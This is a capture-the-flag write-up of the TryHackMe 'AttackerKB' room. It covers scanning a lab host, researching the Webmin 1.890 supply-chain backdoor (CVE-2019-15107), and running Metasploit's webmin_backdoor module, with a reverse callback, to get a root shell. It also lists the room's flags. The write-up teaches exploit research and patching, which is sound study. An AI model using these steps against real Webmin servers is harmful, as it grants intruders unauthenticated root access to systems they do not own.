---
title: "AttackerKB"
description: "A boot2root room that turns Webmin 1.890 enumeration into CVE-2019-15107 research and an unauthenticated Metasploit root shell through the password_change.cgi supply-chain backdoor."
difficulty: "Easy"
tags: ["TryHackMe", "Webmin", "Supply Chain", "CVE-2019-15107", "CVE-2019-15231", "AttackerKB", "Metasploit", "RCE"]
date: "2026-03-28"
---

## Overview

![AttackerKB cover](/assets/screenshots/attackerkb/cover.png)

AttackerKB is a TryHackMe room about using exploit research to make a fast, informed decision. The target exposes Webmin 1.890 on port 10000. That exact version is important: the official 1.890 release shipped with a malicious backdoor in `password_change.cgi`, introduced through a compromise of Webmin's build server. The result is unauthenticated remote code execution as root.

This walkthrough follows the room's intended flow: scan the host, inspect the HTTPS certificate to learn the hostname, research the version on AttackerKB, identify the supply-chain backdoor as CVE-2019-15107/CVE-2019-15231, and run Metasploit's `webmin_backdoor` module with `SSL` enabled. There is no separate privilege-escalation stage because the backdoor runs commands as root.

![AttackerKB attack chain from Webmin enumeration to root](/assets/screenshots/attackerkb/attack-chain.svg)

The local room folder contains the Nmap output, a README documenting the research and exploit path, and a completion file with both flags.

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe |
| Room | AttackerKB (`attackerkb`) |
| Difficulty | Easy |
| Category | Boot2root |
| Target | `10.49.168.190` at scan time (instance-specific) |
| Open ports | 22/SSH, 10000/HTTPS (MiniServ/Webmin) |
| Service | Webmin 1.890 |
| Vulnerability | `password_change.cgi` command injection/backdoor |
| CVEs | CVE-2019-15107, CVE-2019-15231 |
| Attack type | Supply chain compromise |
| Exploit module | `exploit/linux/http/webmin_backdoor` |
| Required option | `SSL true` |
| Skills learned | Version enumeration, exploit research, Metasploit, supply-chain risk |

## Enumeration

### Nmap Scan

```bash
nmap -sV -sC -oN nmap.txt 10.49.168.190
```

```text
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
10000/tcp open  http    MiniServ 1.890 (Webmin httpd)
|_http-server-header: MiniServ/1.890
```

The high port is the interesting service. MiniServ is the web server bundled with Webmin, and version 1.890 is a historically significant release.

![Nmap showing Webmin on port 10000](/assets/screenshots/attackerkb/nmap_scan.png)

### HTTPS and Hostname Discovery

Opening `http://10.49.168.190:10000` produces an SSL-related error because MiniServ expects HTTPS. Switch to:

```text
https://10.49.168.190:10000
```

After accepting the self-signed certificate, inspect the certificate details. The hostname is `source`:

```bash
echo '10.49.168.190 source' | sudo tee -a /etc/hosts
```

Then visit:

```text
https://source:10000
```

The Webmin login portal appears. The hostname is mostly a reconnaissance clue here; the actual exploit does not require a valid login.

### Research with AttackerKB

![AttackerKB dashboard](/assets/screenshots/attackerkb/akb_dashboard.png)

Search AttackerKB for `Webmin password_change.cgi` or `CVE-2019-15107`. The topic identifies:

- affected versions up to Webmin 1.920,
- very high attacker value and exploitability,
- a Metasploit module named `exploit/linux/http/webmin_backdoor`,
- a supply-chain compromise rather than an accidental coding bug.

![Searching for Webmin on AttackerKB](/assets/screenshots/attackerkb/webmin_search.png)

Webmin's own advisory explains that its development build server was compromised in April 2018. A malicious Perl `qx()` statement was inserted into `password_change.cgi`, and the file timestamp was backdated so it would not appear in Git diffs. That code shipped in the official SourceForge release of version 1.890. The same backdoor was reintroduced into 1.900–1.920, but those later versions require the password-expiry feature to be enabled; 1.890 is exploitable in the default install.

The room also asks which Metasploit pull request added the module: **#12219**.

## Initial Access — Metasploit

Launch Metasploit and configure the module:

```bash
msfconsole
use exploit/linux/http/webmin_backdoor
set RHOSTS 10.49.168.190
set LHOST <tun0_ip>
set SSL true
run
```

The `SSL true` option is required because Webmin is served over HTTPS on port 10000. The module sends a crafted request to the backdoored `password_change.cgi` endpoint. The injected value is executed by Perl's `qx()` operator, which runs a shell command and returns its output.

![Webmin vulnerability assessment on AttackerKB](/assets/screenshots/attackerkb/webmin_assessment.png)

The result is a meterpreter or shell session as root. No username, password, or privilege-escalation step is needed.

### Why the exploit works

This vulnerability is not a normal input-validation bug in the traditional sense. The official 1.890 package contained code deliberately planted in the build pipeline. Because Webmin runs as root and the malicious line passes attacker-controlled input to `qx()`, anyone who knows the trigger can execute arbitrary commands with root privileges. Version enumeration is what makes the exploit choice reliable.

## Flags

Both flags are present in the local `.completed` file and match public walkthroughs of the room.

```bash
cat /home/dark/user.txt
# THM{SUPPLY_CHAIN_COMPROMISE}

cat /root/root.txt
# THM{UPDATE_YOUR_INSTALL}
```

| Flag | Location | Value |
|------|----------|-------|
| User | `/home/dark/user.txt` | `THM{SUPPLY_CHAIN_COMPROMISE}` |
| Root | `/root/root.txt` | `THM{UPDATE_YOUR_INSTALL}` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt 10.49.168.190` | Identify SSH and Webmin 1.890 |
| Visit `https://10.49.168.190:10000` | Load the HTTPS Webmin service |
| Inspect TLS certificate | Recover the hostname `source` |
| `echo '10.49.168.190 source' \| sudo tee -a /etc/hosts` | Map the hostname locally |
| AttackerKB search: `Webmin password_change.cgi` | Research the vulnerability and module |
| `msfconsole` | Start Metasploit |
| `use exploit/linux/http/webmin_backdoor` | Load the Webmin backdoor exploit |
| `set RHOSTS 10.49.168.190` | Set the target |
| `set LHOST <tun0_ip>` | Set the callback address |
| `set SSL true` | Use HTTPS for the Webmin service |
| `run` | Exploit the backdoor and get root |
| `cat /home/dark/user.txt` | Read the user flag |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Exact versions matter.** Webmin 1.890 is directly exploitable; later affected versions have an additional configuration requirement. A version scan can turn a broad advisory into a precise exploit choice.

**AttackerKB adds context beyond CVE lists.** Its assessments highlight exploitability, prerequisites, and linked Metasploit modules, which helps prioritize what to test.

**Supply-chain compromise bypasses normal trust.** The backdoor was distributed through an official download channel after the build server was compromised. Source review alone would not have caught the injected code.

**Privileged web interfaces are high-value targets.** Webmin runs with administrative privileges, so a command injection flaw becomes instant root rather than a low-privileged foothold.

**Patch and replace affected builds.** Webmin fixed the issue in 1.930. Systems still running 1.890 should be treated as compromised and rebuilt, not merely patched in place.

## References

- [TryHackMe — AttackerKB](https://tryhackme.com/room/attackerkb)
- [AttackerKB — Webmin password_change.cgi command injection](https://attackerkb.com/topics/hxx3zmiCkR/webmin-password-change-cgi-command-injection)
- [wvu-r7 assessment — AttackerKB](https://attackerkb.com/assessments/4601b37d-1e68-494e-be8b-c45be7ad424c)
- [NVD — CVE-2019-15107](https://nvd.nist.gov/vuln/detail/CVE-2019-15107)
- [Webmin security advisory](https://webmin.com/security)
- [Rapid7 — webmin_backdoor module](https://www.rapid7.com/db/modules/exploit/linux/http/webmin_backdoor/)
- [Metasploit PR #12219](https://github.com/rapid7/metasploit-framework/pull/12219)
- [Rawsec — TryHackMe AttackerKB write-up](https://blog.raw.pm/en/TryHackMe-AttackerKB-write-up)
